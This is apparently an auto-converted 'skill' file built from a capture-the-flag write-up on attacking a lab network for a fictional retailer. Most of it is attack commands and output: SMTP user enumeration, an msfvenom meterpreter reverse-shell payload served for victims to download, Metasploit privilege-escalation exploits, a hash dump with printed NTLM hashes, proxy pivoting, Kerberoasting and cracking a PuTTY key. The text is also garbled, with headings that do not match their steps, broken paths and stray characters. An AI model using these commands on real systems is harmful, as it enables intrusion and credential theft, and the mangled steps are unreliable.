---
id: challenge-1-28-bc4de5
name: 1/28
description: ======================= https://{target_ip} is redirected to https://humongousretail.com. I added that to my hosts ﬁ le
category: web
triggers: [1 28, general, ctf 11]
tools: [ffuf, netcat, python, file, wireshark, tcpdump, hashcat, john, git, smbclient, evil-winrm]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-376a34f56f78
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# 1/28

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-376a34f56f78.json` (`TECH-E5D578FFDB671ECC`)
**Source validation:** `imported`

## When to use

- 1/28
- general
- CTF 11

## Steps

### 1. SMTP ENUMERATION

I had found 4 addresses; sales@humongousretail.com it@humongousretail.com marketing@humongousretail.com legal@humongousretail.com

**Expected:** smtp-user-enum -M RCPT -U / usr / share / SecLists / Usernames / xato-net-10-million-usernames.txt -D humongousretail.com -t {target_ip}

### 2. DNS : {target_ip}

Create an msfvenom payload to execute to gain shells from the 3 desktops. We will use these for pivoting. Download and run the malicious ﬁ le in the target machine using Internet Explorer

```python
# Start http server to downlad the payload from
systemctl start apache2
```

**Expected:** # Create payload msfvenom --platform windows -p windows / meterpreter / reverse_tcp LHOST={target_ip} LPORT=8089 -f exe rev8089.exe

### 3. 9/28

[+] {target_ip} - exploit/windows/local/ms15_051_client_copy_image: The target appears to be vulnerable. [+] {target_ip} - exploit/windows/local/ms16_032_secondary_logon_handle_privesc: The service is running, but could not be validated. VDESKTOP1 with pmorgan has the following possible exploits [+] {target_ip} - exploit/windows/local/always_install_elevated: The target is vulnerable. [+] {target_ip} - exploit/windows/local/bypassuac_eventvwr: The target appears to be vulnerable. [+] {target_ip}

**Expected:** use exploit / windows / local / always_install_elevated set SESSION 1 set payload windows / meterpreter / reverse_tcp set LHOST {target_ip} set LPORT 4444 run ... use post / windows / gather / smart_hashdump set SESSION 4 # or whatever sessions is VDESKTOP3 set -g WORKSPACE Xen run ... # RESULTS [+] Administrator : 500 : aad3b435b51404eeaad3b435b51404ee : 45a45c8b559cef5018f67e39875e5511 ::: [+] ctx_cpsvcuser : 1000 : aad3b435b51404eeaad3b435b51404ee : a7fe1855fa5bd008f99f6f1bddffe20a ::: [+] ba

### 4. Flag3

Run autoroute so we can use these machines as a pivot. Now that we have the route we can set up a socks proxy I next performed a pingsweep and found the below targets

**Expected:** use post / multi / manage / autoroute set SESSION 1 run ... use auxiliary / server / socks4a set SRVHOST 0.0.0.0 run -J ... # Be sure to set the proxies parameter for future metasploit modules set -g Proxies socks4 : 127.0.0.1 : 1080

### 5. DC {target_ip}

Citrix {target_ip} Netscaler {target_ip} I am going to try some Kerberoasting Upload the tools to the machine and then open powershell Next I went to the directories where I uploaded the ﬁ les and ran the GetUserSPNs.ps1 to ﬁ nd possible targets

**Expected:** # Upload invoke-kerberoasting upload / opt / Kerberoast / Invoke-Kerberoast.ps1 C : \\ Windows \\ System32 \\ spool \\ drivers \\ color \\ Invoke- kerberoast.ps1 ... # Upload SPN Enum upload / opt / Kerberoast / kerberoast / GetUserSPNs.ps1 C : \\ Windows \\ System32 \\ spool \\ drivers \\ color \ \ GetUserSPNs.ps1 ... # Enter PowerShell shell load powershell powershell_shell

### 6. Flag4

The private.ppk key is a Putty SSH key. It is password protected which means we need to crack the keys password. This can be done by converting the key to john format before cracking it We need to make our own password list as all of mine had failed.

**Expected:** putty2john private.ppk > private.hash

### 7. PASSWORD=<REDACTED_SECRET>

Now we want to convert the ppk ﬁ le to something we can use Private SSH Key

**Expected:** puttygen private.ppk -O private-openssh -o id_rsa =-09876567890-=-

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
